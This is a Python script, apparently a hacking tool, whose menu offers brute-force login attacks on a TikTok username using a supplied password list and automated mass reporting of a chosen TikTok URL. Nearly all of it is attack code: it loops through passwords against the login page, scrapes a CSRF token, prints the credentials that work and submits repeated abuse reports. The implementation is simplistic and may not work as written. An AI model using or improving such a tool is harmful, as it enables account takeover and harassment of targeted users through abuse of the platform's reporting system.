import os
import time
import random
import requests
from bs4 import BeautifulSoup

def banner():
    print("""
    ██████╗██╗   ██╗██████╗ ███████╗██████╗     ███████╗██████╗ ██╗
    ██╔════╝╚██╗ ██╔╝██╔══██╗██╔════╝██╔══██╗    ██╔════╝██╔══██╗██║
    ██║      ╚████╔╝ ██████╔╝█████╗  ██████╔╝    █████╗  ██████╔╝██║
    ██║       ╚██╔╝  ██╔══██╗██╔══╝  ██╔══██╗    ██╔══╝  ██╔══██╗██║
    ╚██████╗   ██║   ██████╔╝███████╗██║  ██║    ██║     ██████╔╝██║
     ╚═════╝   ╚═╝   ╚═════╝ ╚══════╝╚═╝  ╚═╝    ╚═╝     ╚═════╝ ╚═╝
    """)

def menu():
    print("[IBF 🕵️1] - Brute Force Attacks TikTok")
    print("[IBF 🕵️2] - TikTok Mass Report")

def main():
    banner()
    menu()
    choice = input("Enter your choice: ")

    if choice == "1":
        username = input("Enter TikTok username: ")
        password_list = input("Enter path to password list: ")
        
        with open(password_list, 'r') as f:
            passwords = f.readlines()

        for password in passwords:
            password = password.strip()
            login(username, password)
            
    elif choice == "2":
        tiktok_url = input("Enter TikTok URL to report: ")
        reason = input("Enter reason for reporting: ")
        mass_report(tiktok_url, reason)

def login(username, password):
    url = "https://www.tiktok.com/login"
    headers = {
        "User-Agent": "Mozilla/5.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Connection": "keep-alive",
    }

    session = requests.Session()
    response = session.get(url, headers=headers)
    
    soup = BeautifulSoup(response.text, 'html.parser')
    csrf_token = soup.find('input', {'name': '_csrf_token'})['value']
    
    data = {
        "username": username,
        "password": password,
        "_csrf_token": csrf_token
    }
    
    response = session.post(url, data=data, headers=headers)
    
    if "Login successful" in response.text:
        print(f"[+] Login successful with {username}:{password}")
    else:
        print(f"[-] Failed login with {username}:{password}")

def mass_report(tiktok_url, reason):
    url = "https://www.tiktok.com/report"
    headers = {
        "User-Agent": "Mozilla/5.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Connection": "keep-alive",
    }

    data = {
        "url": tiktok_url,
        "reason": reason
    }

    response = requests.post(url, data=data, headers=headers)
    
    if "Report submitted successfully" in response.text:
        print("[+] Report submitted successfully")
    else:
        print("[-] Failed to submit report")

if __name__ == "__main__":
    main()
